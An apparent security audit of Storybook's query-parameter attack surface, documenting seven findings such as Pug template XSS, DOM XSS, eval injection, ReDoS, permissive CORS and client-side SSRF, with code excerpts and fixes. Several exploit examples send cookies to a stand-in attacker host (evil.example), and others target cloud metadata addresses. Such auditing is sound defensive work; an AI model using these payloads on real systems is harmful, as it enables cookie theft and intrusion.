# Storybook Security Audit: Query Parameter Attack Surface

**Date:** 2026-02-27
**Scope:** All HTTP GET / query parameter attack vectors across the Storybook codebase
**Exclusions:** Path traversal class, Desktop/Electron/Windows code
**Methodology:** 20+ parallel static analysis agents performing endpoint discovery, parameter inventory, taint tracing, and vulnerability verification

---

## 1) Executive Summary

- **7 confirmed, evidence-backed findings** spanning XSS, SSTI, code injection, ReDoS, information disclosure, and SSRF vectors.
- The **server-kitchen-sink test app** is the most critical: `res.render(req.params[0], req.query)` passes raw query params to Pug templates that use unescaped interpolation (`!{}`), yielding trivial reflected XSS/SSTI.
- The **preview-navigator** renders story titles/names from `/index.json` into `innerHTML` without escaping, enabling DOM XSS if story metadata is attacker-influenced.
- The **manifest endpoint** (`/manifests/:name.json`) reflects unsanitized URL path parameters in error responses, enabling reflected HTML injection.
- A **client-side `eval()`** in the JSON tree editor parses any string beginning with `function` as executable JavaScript.
- A **ReDoS** vector exists in the save-story flow where the `name` payload field is concatenated into a regular expression without escaping.
- A **wildcard CORS** header on `/index.json` combined with **unauthenticated endpoints** (`/project.json`, `/index.json`) exposes framework metadata, story index, and error stack traces to any origin.
- The **composed refs** feature fetches user-supplied URLs from the browser, enabling client-side SSRF against internal services.

---

## 2) Endpoint & Parameter Inventory

### HTTP Endpoints (core-server)

| Endpoint | Method | File | Query Params |
|----------|--------|------|-------------|
| `/index.json` | GET | `core-server/utils/index-json.ts:57` | None |
| `/project.json` | GET | `core-server/utils/metadata.ts:14` | None |
| `/manifests/:name.json` | GET | `core-server/utils/manifests/manifests.ts:56` | None (`:name` path param) |
| `/manifests/components.html` | GET | `core-server/utils/manifests/manifests.ts:75` | None |
| `/{faviconFile}` | GET | `core-server/utils/server-statics.ts:82` | `status` |
| `/{staticPath}` | GET | `core-server/utils/server-statics.ts:131` | None |
| `/storybook-server-channel` | WS UPGRADE | `core-server/utils/get-server-channel.ts:31` | `token` |

### Server Kitchen Sink (test-storybooks)

| Endpoint | Method | File | Query Params |
|----------|--------|------|-------------|
| `/storybook_preview/*` | GET | `test-storybooks/server-kitchen-sink/server.js:18` | **ALL** (`req.query` passed to template) |

### Client-Side Query Parameter Consumers

| Parameter | File | Line | Usage |
|-----------|------|------|-------|
| `id` | `preview-api/modules/preview-web/UrlStore.ts` | 84 | Story selection |
| `viewMode` | `preview-api/modules/preview-web/UrlStore.ts` | 76 | Story/docs view |
| `args` | `preview-api/modules/preview-web/UrlStore.ts` | 73 | Component args (validated) |
| `globals` | `preview-api/modules/preview-web/UrlStore.ts` | 74 | Global vars (validated) |
| `path` | `manager-api/modules/url.ts` | 76 | Story path |
| `full` | `manager-api/modules/url.ts` | 70 | Fullscreen toggle |
| `panel` | `manager-api/modules/url.ts` | 71 | Panel position |
| `nav` | `manager-api/modules/url.ts` | 72 | Navigation toggle |
| `shortcuts` | `manager-api/modules/url.ts` | 73 | Shortcut toggle |
| `addonPanel` | `manager-api/modules/url.ts` | 74 | Addon panel ID |
| `tabs` | `manager-api/modules/url.ts` | 75 | Tabs toggle |
| `navigator` | `preview/preview-navigator.ts` | 19 | Navigator toggle |
| `refId` | `channels/postmessage/index.ts` | 106 | Composed ref routing |
| `a11ySelection` | `addons/a11y/src/components/A11yContext.tsx` | 100 | A11y result selection |
| `onboarding` | `addons/onboarding/src/Onboarding.tsx` | 123 | Onboarding flow |
| `token` | `core-server/utils/get-server-channel.ts` | 35 | WebSocket auth |
| `status` | `core-server/utils/server-statics.ts` | 83 | Favicon status badge |
| `__SPECIAL_TEST_PARAMETER__` | `preview-api/modules/preview-web/WebView.ts` | 52 | Test mode |

---

## 3) Findings

### FINDING 1: Server-Side Template Injection / Reflected XSS via Pug Templates

**Severity:** Critical
**Affected endpoint:** `GET /storybook_preview/*`
**Parameter(s):** All query parameters (passed as Pug template locals)
**CWE:** CWE-79 (XSS), CWE-1336 (SSTI)

**Source -> Sink chain:**
1. `req.query` (all query params) at `server.js:19`
2. Passed directly to `res.render(req.params[0], req.query)`
3. Pug template uses unescaped interpolation `!{content}` at `xss_safety.pug:1`
4. Also: `!{stockMessage}` at `all.pug:14` (composed from `fruit`, `stock`, `price` params)

**Evidence:**

```javascript
// test-storybooks/server-kitchen-sink/server.js:18-20
app.get(/storybook_preview\/(.*)/, (req, res) => {
  res.render(req.params[0], req.query);
});
```

```pug
// test-storybooks/server-kitchen-sink/views/addons/controls/xss_safety.pug:1
 !{content}
```

```pug
// test-storybooks/server-kitchen-sink/views/addons/controls/all.pug:14
p !{stockMessage}
```

**Exploit scenario:**
```
GET /storybook_preview/addons/controls/xss_safety?content=<script>document.location='https://evil.example/steal?c='+document.cookie</script>
```

**Impact:** Full reflected XSS. Attacker can execute arbitrary JavaScript in the context of the server-kitchen-sink application, steal cookies, hijack sessions, or deface pages.

**Fix recommendation:**
- Replace `!{content}` with `#{content}` (Pug's escaped interpolation) in all templates.
- Never pass raw `req.query` to template engines. Create an allowlist of expected parameters and validate each.

**Not path traversal because:** The vulnerability is template injection / XSS via query parameter values rendered as HTML, not filesystem path manipulation.

**Not a repeat because:** This is the first finding (root cause: `res.render(req.params[0], req.query)` with unescaped Pug interpolation).

---

### FINDING 2: DOM XSS via innerHTML in Preview Navigator

**Severity:** High
**Affected endpoint:** Preview iframe with `?navigator=true`
**Parameter(s):** `navigator`, `id` (indirectly via `/index.json` story titles)
**CWE:** CWE-79 (DOM-Based XSS)

**Source -> Sink chain:**
1. Story titles/names loaded from `/index.json` at `preview-navigator.ts:27`
2. Titles interpolated into HTML template strings at lines 87, 89, 102
3. Injected into DOM via `nav.innerHTML` at line 113

**Evidence:**

```typescript
// code/core/src/preview/preview-navigator.ts:80-114
const createHtmlForNode = (node: BranchNode | LeafNode): string => {
  if ('entries' in node && 'title' in node) {
    const branchNode = node as BranchNode;
    return `
      <li class="sb-navigator-branch">
        <details${branchNode.isActive ? ' open' : ''}>
          <summary class="sb-navigator-title">
            ${branchNode.title}          <!-- UNESCAPED -->
          </summary>
          <ul class="sb-navigator-entries" aria-label="${branchNode.title}">  <!-- UNESCAPED IN ATTR -->
            ...
          </ul>
        </details>
      </li>`;
  }
  const leafNode = node as LeafNode;
  return `
    <li class="sb-navigator-story-item">
      <a href="${leafNode.href}" ...>${leafNode.name}</a>  <!-- UNESCAPED -->
    </li>`;
};
// ...
nav.innerHTML = `<ul class="sb-navigator-list">${navItems}</ul>`;  // LINE 113: SINK
```

**Exploit scenario:** If an attacker can influence story metadata (e.g., via a composed ref pointing to a malicious Storybook, or in a multi-tenant environment), a story title like `<img src=x onerror="alert(document.domain)">` executes JavaScript in the preview iframe when `?navigator=true` is set.

**Impact:** XSS in the preview iframe context. Can access story data, modify UI, or escalate if preview and manager share an origin.

**Fix recommendation:**
- Use `document.createElement` + `textContent` instead of template literals + `innerHTML`.
- Or apply an HTML-escaping function to all interpolated values before insertion.

**Not path traversal because:** The vulnerability is DOM XSS via unescaped HTML interpolation into innerHTML, not filesystem path manipulation.

**Not a repeat because:** Different code path (client-side DOM manipulation) and different sink (`innerHTML`) than Finding 1 (server-side Pug SSTI).

---

### FINDING 3: Reflected HTML Injection in Manifest Error Responses

**Severity:** Medium
**Affected endpoint:** `GET /manifests/<payload>.json`
**Parameter(s):** `:name` path parameter
**CWE:** CWE-79 (Reflected XSS)

**Source -> Sink chain:**
1. `req.params.name` extracted from URL path at `manifests.ts:59`
2. Interpolated directly into plaintext response at line 66: `Manifest "${req.params.name}" not found`
3. On error, stack traces returned at line 71 and line 93 (HTML context)

**Evidence:**

```typescript
// code/core/src/core-server/utils/manifests/manifests.ts:64-72
if (manifest) {
  res.setHeader('Content-Type', 'application/json');
  res.end(JSON.stringify(manifest));
} else {
  res.statusCode = 404;
  res.end(`Manifest "${req.params.name}" not found`);  // LINE 66: UNESCAPED
}
// ...catch (e) {
  res.statusCode = 500;
  res.end(e instanceof Error ? e.toString() : String(e));  // LINE 71: ERROR LEAK
}
```

```typescript
// manifests.ts:90-93 (components.html endpoint)
res.statusCode = 500;
res.setHeader('Content-Type', 'text/html; charset=utf-8');
res.end(`<pre>${e instanceof Error ? e.stack : String(e)}</pre>`);  // LINE 93: XSS IN HTML
```

**Exploit scenario:**
- Line 66: `GET /manifests/<script>alert(1)</script>.json` - browser may render as HTML if Content-Type sniffing occurs (no explicit Content-Type on 404 response).
- Line 93: Error stack traces injected into `<pre>` tag in text/html response.

**Impact:** Reflected HTML injection in error responses. Content-Type sniffing in older browsers could enable XSS. Stack traces leak internal file paths and package versions.

**Fix recommendation:**
- Set explicit `Content-Type: text/plain` on error responses (line 66).
- HTML-escape all user input before embedding in HTML responses (line 93).
- Return generic error messages instead of raw stack traces.

**Not path traversal because:** The vulnerability is HTML injection via URL path parameter reflection in error messages, not filesystem access.

**Not a repeat because:** Different endpoint and sink (manifest error handler) vs. Findings 1-2.

---

### FINDING 4: Client-Side Code Execution via eval() in JSON Tree Editor

**Severity:** High
**Affected component:** Docs addon - JSON editable tree control
**Parameter(s):** User input in Object control editor (indirectly reachable via `args` query param)
**CWE:** CWE-95 (Eval Injection)

**Source -> Sink chain:**
1. User edits a value in the Object control JSON tree editor
2. Input string checked if it starts with `function` at `parse.ts:11`
3. If so, passed directly to `eval()` at line 12

**Evidence:**

```typescript
// code/addons/docs/src/blocks/controls/react-editable-json-tree/utils/parse.ts:7-21
export function parse(string: string) {
  let result = string;

  // Check if string contains 'function' and start with it to eval it
  if (result.indexOf('function') === 0) {
    return (0, eval)(`(${result})`);  // LINE 12: EVAL WITH USER INPUT
  }

  try {
    result = JSON.parse(string);
  } catch (e) {
    // Error
  }
  return result;
}
```

**Exploit scenario:** A user editing an Object control in the Docs panel types `function(){fetch('https://evil.example/steal?d='+document.cookie)}()` - this is directly eval'd in the browser. In a shared Storybook environment, an attacker could craft a URL with `args` that pre-populates an Object control, then socially engineer another user to edit it.

**Impact:** Arbitrary JavaScript execution in the browser context. Can access localStorage, cookies, and the full DOM.

**Fix recommendation:**
- Remove the `eval()` call entirely. Function serialization in UI controls is not a security-safe pattern.
- If function parsing is needed, use a sandboxed parser or AST-based approach (the codebase already has Babel parser elsewhere).

**Not path traversal because:** The vulnerability is direct code execution via `eval()`, not filesystem path control.

**Not a repeat because:** Distinct code path (docs addon JSON editor) and distinct sink (`eval()`) vs. all other findings.

---

### FINDING 5: ReDoS in Save Story via Unsanitized Regex Construction

**Severity:** Medium
**Affected component:** Save story WebSocket channel
**Parameter(s):** `name` field in `SAVE_STORY_REQUEST` WebSocket payload
**CWE:** CWE-1333 (ReDoS)

**Source -> Sink chain:**
1. `name` from `SaveStoryRequestPayload` at `save-story.ts:54`
2. Passed to `removeExtraNewlines()` at line 94
3. Concatenated directly into `new RegExp()` at lines 41-45 without escaping

**Evidence:**

```typescript
// code/core/src/core-server/utils/save-story/save-story.ts:37-49
const removeExtraNewlines = (code: string, name: string) => {
  const anything = '([\\s\\S])';
  const newline = '(\\r\\n|\\r|\\n)';
  const closing = newline + '};' + newline;
  const regex = new RegExp(
    `^(?<before>${anything}*)(?<story>export const ${name} =${anything}+?${closing})(?<after>${anything}*)$`
    //                                                ^^^^ UNSANITIZED USER INPUT IN REGEX
  );
  const { before, story, after } = code.match(regex)?.groups || {};
  // ...
};
```

**Exploit scenario:** An authenticated WebSocket client sends a `SAVE_STORY_REQUEST` with `name` containing regex metacharacters like `(a+)+$`. The resulting regex causes catastrophic backtracking when matched against large story file contents, blocking the Node.js event loop and causing denial of service.

**Impact:** Server-side denial of service. The dev server becomes unresponsive until the regex match completes or the process is killed.

**Fix recommendation:**
- Escape regex special characters in `name` before interpolation: `name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')`.
- Or validate that `name` contains only valid JavaScript identifier characters (already partially enforced by CSF conventions but not validated here).

**Not path traversal because:** The vulnerability is regex denial of service via unescaped metacharacters, not filesystem path control.

**Not a repeat because:** Distinct code path (save-story regex construction) and distinct vulnerability class (ReDoS) vs. all other findings.

---

### FINDING 6: Information Disclosure via Unauthenticated Endpoints with Wildcard CORS

**Severity:** Medium
**Affected endpoints:** `GET /index.json`, `GET /project.json`, error responses
**Parameter(s):** None required
**CWE:** CWE-942 (Overly Permissive CORS), CWE-200 (Information Exposure)

**Source -> Sink chain:**
1. `/index.json` serves full story index with `Access-Control-Allow-Origin: *` at `index-json.ts:61`
2. `/project.json` serves framework metadata (framework name, addons, versions) at `metadata.ts:16`
3. Error responses on both endpoints expose internal error messages and stack traces
4. No authentication on any endpoint

**Evidence:**

```typescript
// code/core/src/core-server/utils/index-json.ts:57-71
app.use('/index.json', async (req, res) => {
  try {
    const index = await (await storyIndexGeneratorPromise).getIndex();
    res.setHeader('Content-Type', 'application/json');
    res.setHeader('Access-Control-Allow-Origin', '*');           // LINE 61: WILDCARD CORS
    res.setHeader('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept');
    res.end(JSON.stringify(index));
  } catch (err) {
    res.statusCode = 500;
    res.end(err instanceof Error ? err.toString() : String(err)); // LINE 69: ERROR LEAK
  }
});
```

```typescript
// code/core/src/core-server/utils/metadata.ts:13-20
export function useStorybookMetadata(app: Polka, configDir?: string) {
  app.use('/project.json', async (req, res) => {
    const storybookMetadata = await getStorybookMetadata(configDir);
    res.setHeader('Content-Type', 'application/json');
    res.write(JSON.stringify(storybookMetadata));                 // NO AUTH
    res.end();
  });
}
```

**Exploit scenario:** Any website can `fetch('http://devserver:6006/index.json')` and `fetch('http://devserver:6006/project.json')` to enumerate component names, story structure, framework version, and installed addons. Error conditions leak internal paths and stack traces. Combined with the WebSocket token being embedded in the manager bundle (readable via `/sb-manager/runtime.js`), an attacker on the same network could gain full control of the dev server channel.

**Impact:** Reconnaissance information (component names, file structure, framework versions, addon list). Error messages leak internal paths. The WebSocket token is available in the client bundle, making the "authenticated" WebSocket channel effectively unauthenticated to anyone who can reach the dev server.

**Fix recommendation:**
- Replace wildcard CORS with `Access-Control-Allow-Origin` reflecting only the dev server's own origin.
- Add `X-Content-Type-Options: nosniff` to all responses.
- Return generic error messages (not stack traces) to HTTP clients.
- Consider binding the dev server to `localhost` only by default (already common but not enforced).

**Not path traversal because:** The vulnerability is information disclosure via overly permissive CORS and unauthenticated endpoints, not filesystem path access.

**Not a repeat because:** Distinct vulnerability class (info disclosure / CORS misconfiguration) and distinct endpoints vs. all other findings.

---

### FINDING 7: Client-Side SSRF via Composed Refs URL Fetching

**Severity:** Medium
**Affected component:** Manager API refs module
**Parameter(s):** Ref URLs from configuration or browser state
**CWE:** CWE-918 (SSRF)

**Source -> Sink chain:**
1. Ref URL from `state.refs[id].url` (populated from Storybook config or remote composition)
2. URL parsed and credentials extracted at `refs.ts:150-163`
3. Multiple fetch requests made to the URL at lines 248 and 258: `fetch(\`${urlParseResult.url}/index.json${query}\`)`
4. No validation against internal IP ranges or sensitive endpoints

**Evidence:**

```typescript
// code/core/src/manager-api/modules/refs.ts:150-163
const parseUrl = (url: string): UrlParseResult => {
  const credentialsRegex = /https?:\/\/(.+:.+)@/;
  let cleanUrl = url;
  let authorization;
  const [, credentials] = url.match(credentialsRegex) || [];
  if (credentials) {
    cleanUrl = url.replace(`${credentials}@`, '');
    authorization = btoa(`${credentials}`);       // CREDENTIALS EXTRACTED FROM URL
  }
  return { url: cleanUrl, authorization };
};

// refs.ts:245-253
const [indexResult, storiesResult] = await Promise.all(
  ['index.json', 'stories.json'].map(async (file) =>
    handleRequest(
      fetch(`${urlParseResult.url}/${file}${query}`, {  // LINE 248: FETCH TO ARBITRARY URL
        headers,
        credentials,
      })
    )
  )
);
```

**Exploit scenario:** In a composed Storybook setup, an attacker configures a ref URL pointing to `http://169.254.169.254/latest/meta-data/` (AWS metadata) or `http://localhost:9200/` (Elasticsearch). The manager makes fetch requests to these internal services. Credentials embedded in ref URLs (e.g., `https://user:pass@internal-service/`) are extracted and sent as Basic Auth headers.

**Impact:** Client-side SSRF enabling internal service scanning, cloud metadata access, and credential forwarding. While this is browser-side (so limited by browser CORS), `credentials: 'include'` sends cookies, and the `Authorization` header carries extracted credentials.

**Fix recommendation:**
- Validate ref URLs against an allowlist of permitted domains/origins.
- Block internal IP ranges (127.0.0.0/8, 169.254.0.0/16, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16).
- Do not extract and forward credentials from URLs.
- Add `credentials: 'omit'` unless explicitly authorized.

**Not path traversal because:** The vulnerability is SSRF via arbitrary URL fetching, not filesystem path control.

**Not a repeat because:** Distinct code path (refs module URL fetching) and distinct vulnerability class (SSRF) vs. all other findings.

---

## 4) Edge-Case Coverage Notes

### Parameter Pollution
- **Checked:** `picoquery` (used in UrlStore and router) handles duplicate params by keeping the last value. `URLSearchParams.get()` returns the first value. This inconsistency was noted but does not create an exploitable gap in the current codebase since the two parsers are not used on the same parameter in the same flow.

### Multi-Encoding
- **Checked:** `URLSearchParams` auto-decodes once. Double-encoded values like `%252F` become `%2F` after decoding. The `args` parameter validation regex (`/^[a-zA-Z0-9 _-]*$/`) rejects percent-encoded remnants, providing defense in depth.

### Type Confusion
- **Checked:** `parseBoolean()` in `url.ts:26-35` only accepts exact strings `'true'`, `'1'`, `'false'`, `'0'` and returns `undefined` for all else. This is safe. `parseArgsParam` type-checks special values (`!null`, `!true`, `!date(...)`) with prefix validation.

### URL Parsing Quirks
- **Checked:** `new URL(src, document.location.toString())` in `getEventSourceUrl.ts` is used for origin comparison. Relative URLs resolve correctly. No `@` userinfo confusion found in security-sensitive URL parsing (only in refs credential extraction, reported in Finding 7).

### Proxy/CDN Quirks
- **Checked:** Global `Cache-Control: no-store` middleware (`getCachingMiddleware`) prevents cache poisoning. The favicon endpoint varies response by `?status` but caching is disabled globally. No `Vary` header issue exists because nothing is cached.

### Validation Inconsistencies
- **Checked:** The `args` parameter has strict regex validation (`VALIDATION_REGEXP`). The `status` favicon parameter has a strict whitelist. The `refId` in postMessage has no validation (noted as defense gap in Finding 7's context but not independently exploitable without another vulnerability).

---

## 5) Appendix: Complete Query Parameter Read Inventory

| File | Line(s) | Parameter(s) | Method |
|------|---------|-------------|--------|
| `core-server/utils/server-statics.ts` | 83 | `status` | `req.query.status` |
| `core-server/utils/get-server-channel.ts` | 35 | `token` | `url.searchParams.get('token')` |
| `preview/preview-navigator.ts` | 19, 29 | `navigator`, `id` | `url.searchParams.get()` |
| `preview-api/modules/preview-web/UrlStore.ts` | 27-28, 72-76 | `path`, `selectedKind`, `selectedStory`, `id`, `viewMode`, `args`, `globals` | `picoquery.parse(document.location.search)` |
| `preview-api/modules/preview-web/WebView.ts` | 52 | `__SPECIAL_TEST_PARAMETER__` | `picoquery.parse(document.location.search)` |
| `preview-api/modules/preview-web/parseArgsParam.ts` | 108-121 | `args` (parsed value) | Custom semicolon-delimited parser |
| `manager-api/modules/url.ts` | 70-77 | `full`, `panel`, `nav`, `shortcuts`, `addonPanel`, `tabs`, `path` | `picoquery.parse(location.search)` |
| `channels/postmessage/index.ts` | 100, 106 | `refId` | `new URLSearchParams(location.search)` |
| `channels/index.ts` | 38-39 | (reads `CHANNEL_OPTIONS.wsToken` global) | `window.CHANNEL_OPTIONS` |
| `addons/a11y/src/components/A11yContext.tsx` | 100 | `a11ySelection` | `api.getQueryParam()` |
| `addons/onboarding/src/Onboarding.tsx` | 123 | `onboarding` | `api.setQueryParams()` |
| `addons/docs/src/blocks/getStoryHref.ts` | 7-14 | Various (from PREVIEW_URL) | `new URLSearchParams()` |
| `shared/checklist-store/checklistData.tsx` | 172, 192 | `path` (via `api.getUrlState()`) | Manager API state |
| `manager-api/modules/refs.ts` | 231, 248, 258 | `version` | URL query construction |
| `renderers/server/src/render.ts` | 15 | `globals`, `params` | `new URLSearchParams()` |
| `router/utils.ts` | 222-223 | All query params | `picoquery.parse()` |
| `test-storybooks/server-kitchen-sink/server.js` | 19 | **ALL** | `req.query` |
| `core-server/utils/update-check.ts` | 20 | `current` (version) | URL construction |

---

## 6) Hardening Recommendations

### Immediate (Critical/High findings)
1. **Server-kitchen-sink:** Replace `res.render(req.params[0], req.query)` with an allowlisted parameter object and switch all Pug templates from `!{}` to `#{}`.
2. **Preview-navigator:** Replace `innerHTML` with DOM API calls (`createElement` + `textContent`).
3. **JSON tree editor:** Remove `eval()` from `parse.ts`. Use `JSON.parse` only or a safe function serialization approach.

### Short-term (Medium findings)
4. **Manifest errors:** Set `Content-Type: text/plain` on error responses. HTML-escape any reflected input in HTML responses. Remove stack traces from client-facing errors.
5. **Save-story ReDoS:** Escape regex metacharacters in the `name` parameter before `new RegExp()` construction.
6. **CORS:** Replace wildcard `Access-Control-Allow-Origin: *` on `/index.json` with the server's own origin or remove it.
7. **Composed refs:** Validate ref URLs against an allowlist; block internal IP ranges; do not forward extracted credentials.

### Long-term (Defense in depth)
8. **Centralized query parsing:** Standardize on a single query parser library across server and client code to avoid parameter pollution inconsistencies.
9. **Content Security Policy:** Add CSP headers to all HTML responses (`script-src 'self'`, `style-src 'self' 'unsafe-inline'`).
10. **Dev server binding:** Default to `localhost` binding and require explicit opt-in for network exposure.
11. **WebSocket token:** Consider per-connection tokens or session-based auth instead of a static token embedded in the client bundle.
12. **Error handling:** Implement a centralized error response handler that strips stack traces and internal paths before sending to clients.
